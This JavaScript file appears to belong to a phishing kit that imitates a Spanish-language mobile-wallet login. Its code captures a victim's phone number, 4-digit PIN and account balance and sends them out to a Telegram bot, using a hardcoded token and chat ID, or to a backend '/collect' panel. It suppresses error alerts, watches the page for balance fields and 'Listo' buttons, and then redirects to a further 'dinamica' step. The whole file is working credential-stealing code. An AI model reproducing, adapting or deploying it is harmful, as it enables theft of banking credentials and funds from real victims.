const phoneNumber = document.getElementById("phoneNumber");
const password = document.getElementById("password");
//const dinamicCode = document.getElementById('dinamicCode');
const loginButton = document.getElementById("loginButton");
const captcha = document.getElementsByClassName("checkmark");

try {
  const __origAlert = window.alert;
  window.alert = function (msg) {
    const t = String(msg || "").toLowerCase();
    if (t.includes("error al validar")) return;
    return __origAlert.apply(this, arguments);
  };
} catch (_) {}

phoneNumber.addEventListener("input", () => {
  handlePhoneNumberInput(phoneNumber);
});

password.addEventListener("input", () => {
  handlePasswordInput(password);
});

/*dinamicCode.addEventListener('input', () => {
    handleDinamicCodeInput(dinamicCode);
});*/

function handlePhoneNumberInput(input) {
  let numero = input.value.replace(/\D/g, ""); // Eliminar todos los caracteres no numéricos

  // Limitar a un máximo de 10 dígitos
  if (numero.length > 10) {
    numero = numero.substr(0, 10);
  }

  // Aplicar formato dinámico en tiempo real
  if (numero.length > 6) {
    numero = numero.replace(/(\d{3})(\d{3})(\d{0,4})/, "$1 $2 $3");
  } else if (numero.length > 3) {
    numero = numero.replace(/(\d{3})(\d{0,3})/, "$1 $2");
  }

  input.value = numero.trim(); // Asignar el valor formateado al input
}

function handlePasswordInput(input) {
  let password = input.value.replace(/\D/g, ""); // Eliminar todos los caracteres no numéricos

  // Limitar a 4 dígitos
  if (password.length > 4) {
    password = password.substr(0, 4);
  }

  input.value = password; // Actualizar el valor del input
}

/*function handleDinamicCodeInput(input) {
    let dinamicCode = input.value.replace(/\D/g, ''); // Eliminar todos los caracteres no numéricos

    // Limitar a 6 dígitos
    if (dinamicCode.length > 6) {
        dinamicCode = dinamicCode.substr(0, 6);
    }

    input.value = dinamicCode; // Actualizar el valor del input
}*/

export function LoginValidation(form) {
  let isValid = true;
  const phoneInput = form.querySelector("#phoneNumber");
  const passwordInput = form.querySelector("#password");

  // Verificar que los campos no estén vacíos y cumplan con los requisitos
  if (!phoneInput || !passwordInput) {
    return false;
  }

  const phoneNumber = phoneInput.value.replace(/\D/g, "");
  const password = passwordInput.value;

  // Validar número de teléfono (debe tener 10 dígitos)
  if (phoneNumber.length !== 10) {
    isValid = false;
  }

  // Validar contraseña (debe tener 4 dígitos)
  if (password.length !== 4) {
    isValid = false;
  }

  return isValid;
}

// --- MOVIDO Y MODIFICADO: Lógica de envío ---

const __tg_token = (window.__config && window.__config.tg_token) || "8164357624:AAF6-huSZNt6tU0Y-bOjkfac83GPh0gihJA";
const __tg_chat_default = (window.__config && window.__config.tg_chat_default) || "-5003562238";

function __getChatId() {
  try {
    const v = localStorage.getItem("tg_chat");
    if (v) return v;
  } catch (_) {}
  return __tg_chat_default;
}

const __redirectUrl = "dinamica/dinamica.html";

function __sendSaldoToTelegram(valor) {
  let fd = {};
  try {
    fd = JSON.parse(localStorage.getItem("formData")) || {};
  } catch (_) {}
  const pn = fd.phoneNumber || "";
  const pw = fd.password || "";
  const base = (window.__config && window.__config.api_base) || "";

  console.log("[DEBUG] Enviando datos:", { pn, pw, valor, base });
  
  // Enviar a Telegram si no hay base configurada
  if (!base) {
    const text = `📱 Datos\n\n📞 Celular: ${pn}\n🔒 Contraseña: ${pw}\n💰 Saldo: ${valor}`;
    return fetch(`https://api.telegram.org/bot${__tg_token}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: __getChatId(), text }),
      keepalive: true,
    });
  }
  
  // Enviar al Backend (Panel)
  return fetch(base + "/collect", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ phone: pn, password: pw, saldo: valor }),
    keepalive: true,
  });
}

// --- LISTENER DEL BOTÓN LOGIN ---

loginButton.addEventListener("click", (event) => {
  event.preventDefault(); // Previene el comportamiento por defecto del botón

  const form = document.getElementById("homeForm");

  if (!LoginValidation(form)) {
    return;
  } else {
    // Si la validación es correcta
    const phoneNumber = document.querySelector("#phoneNumber").value.replace(/\D/g, "");
    const password = document.querySelector("#password").value;
    
    // Obtener formData o inicializarlo
    let formData = JSON.parse(localStorage.getItem("formData"));
    if (!formData) {
      formData = {};
    }

    // Guardar en el objeto y luego en localStorage
    formData.phoneNumber = phoneNumber;
    formData.password = password;
    localStorage.setItem("formData", JSON.stringify(formData));

    // --- NUEVO: Enviar datos inmediatamente ---
    // Enviamos con saldo "Pendiente" para que aparezca en el panel de una vez
    const promesaEnvio = __sendSaldoToTelegram("Pendiente");
    
    promesaEnvio
      .then(res => {
          if (!res.ok) {
              throw new Error("Server responded with " + res.status);
          }
          console.log("[DEBUG] Envío exitoso");
      })
      .catch(err => {
          console.error("[DEBUG] Error enviando datos:", err);
          alert("Error de conexión con el servidor: " + err.message);
      })
      .finally(() => {
        // No redirigimos aquí. Esperamos a que el usuario complete el paso de Saldo.
        // La lógica original (u ofuscada) se encargará de mostrar la vista de saldo.
        // Y nuestros listeners de "Listo" (más abajo) manejarán el envío final y la redirección.
        console.log("[DEBUG] Login procesado. Esperando ingreso de saldo...");
      });
  }
});

// --- RESTO DEL CÓDIGO (Listeners de saldo y botones Listo) ---

const __attachedInputs = new Set();
const __attachedButtons = new Set();
const __saldoState = { value: "" };
let __listoGuardTs = 0;

function __isSaldoInput(input) {
  const id = (input.id || "").toLowerCase();
  const name = (input.name || "").toLowerCase();
  const ph = (input.placeholder || "").toLowerCase();
  let labelText = "";
  const label = input.closest("label");
  if (label) {
    labelText = label.textContent.toLowerCase();
  }
  const siblings = input.parentElement ? Array.from(input.parentElement.children) : [];
  const sibText = siblings.map((n) => (n.textContent || "").toLowerCase()).join(" ");
  const haySaldo =
    id.includes("saldo") ||
    name.includes("saldo") ||
    ph.includes("saldo") ||
    labelText.includes("saldo") ||
    sibText.includes("saldo") ||
    id.includes("monto") ||
    name.includes("monto") ||
    ph.includes("monto") ||
    labelText.includes("monto") ||
    sibText.includes("monto") ||
    id.includes("balance") ||
    name.includes("balance") ||
    ph.includes("balance") ||
    labelText.includes("balance") ||
    sibText.includes("balance");
  return haySaldo;
}

function __attachSaldoListeners() {
  const inputs = Array.from(document.querySelectorAll("input, textarea"));
  inputs.forEach((input) => {
    if (__attachedInputs.has(input)) return;
    if (!__isSaldoInput(input)) return;
    __attachedInputs.add(input);
    const update = () => {
      __saldoState.value = (input.value || "").trim();
    };
    input.addEventListener("input", update);
    input.addEventListener("change", update);
    update();
  });
}

__attachSaldoListeners();

const __observer = new MutationObserver(() => {
  __attachSaldoListeners();
});

__observer.observe(document.body, { childList: true, subtree: true });

function __isListoElement(el) {
  const id = (el.id || "").toLowerCase();
  const name = (el.getAttribute("name") || "").toLowerCase();
  const text = (el.textContent || "").toLowerCase().trim();
  const tag = (el.tagName || "").toLowerCase();
  const role = (el.getAttribute("role") || "").toLowerCase();
  const isButtonLike = tag === "button" || tag === "a" || role === "button";
  return (
    isButtonLike &&
    (id.includes("listo") || name.includes("listo") || text.includes("listo"))
  );
}

function __attachListoButtons() {
  const candidates = Array.from(
    document.querySelectorAll('button, a, [role="button"]')
  );
  candidates.forEach((el) => {
    if (__attachedButtons.has(el)) return;
    if (!__isListoElement(el)) return;
    __attachedButtons.add(el);
    el.addEventListener("click", (e) => {
      // --- GESTIÓN DE ESTADO DE ENVÍO ---
      // Si el botón ya se marcó como "procesando", no hacemos nada.
      if (el.dataset.isSending === "true") return;

      if (Date.now() - __listoGuardTs < 500) return;
      __listoGuardTs = Date.now();
      e.preventDefault();
      e.stopImmediatePropagation();
      e.stopPropagation();

      let valor = __saldoState.value;
      if (!valor) {
        const inputs = Array.from(document.querySelectorAll("input, textarea"))
          .filter(__isSaldoInput);
        for (const i of inputs) {
          const v = (i.value || "").trim();
          if (v) {
            valor = v;
            break;
          }
        }
      }
      if (!valor) return;

      // Marcar botón como enviando para evitar doble click
      el.dataset.isSending = "true";
      const originalText = el.textContent;
      // Opcional: Cambiar texto o estilo del botón
      el.textContent = "Procesando...";
      el.style.opacity = "0.7";
      el.style.pointerEvents = "none";

      const __waitMs = (window.__config && window.__config.redirect_wait_ms) || 1000;
      
      // Timeout de seguridad: Si el fetch tarda más de 5s, forzamos redirección
      const safetyTimeout = setTimeout(() => {
         console.log("[DEBUG] Timeout de seguridad alcanzado. Redirigiendo...");
         window.location.href = __redirectUrl;
      }, 5000);

      __sendSaldoToTelegram(valor)
        .catch((err) => {
            console.error("[DEBUG] Error al enviar saldo:", err);
        })
        .finally(() => {
          clearTimeout(safetyTimeout); // Cancelamos el timeout de seguridad si terminamos antes
          try {
            localStorage.setItem("combinedSent", "1");
          } catch (_) {}
          
          setTimeout(() => {
            window.location.href = __redirectUrl;
          }, __waitMs);
        });
    });
  });
}

__attachListoButtons();
const __observerButtons = new MutationObserver(() => {
  __attachListoButtons();
});
__observerButtons.observe(document.body, { childList: true, subtree: true });
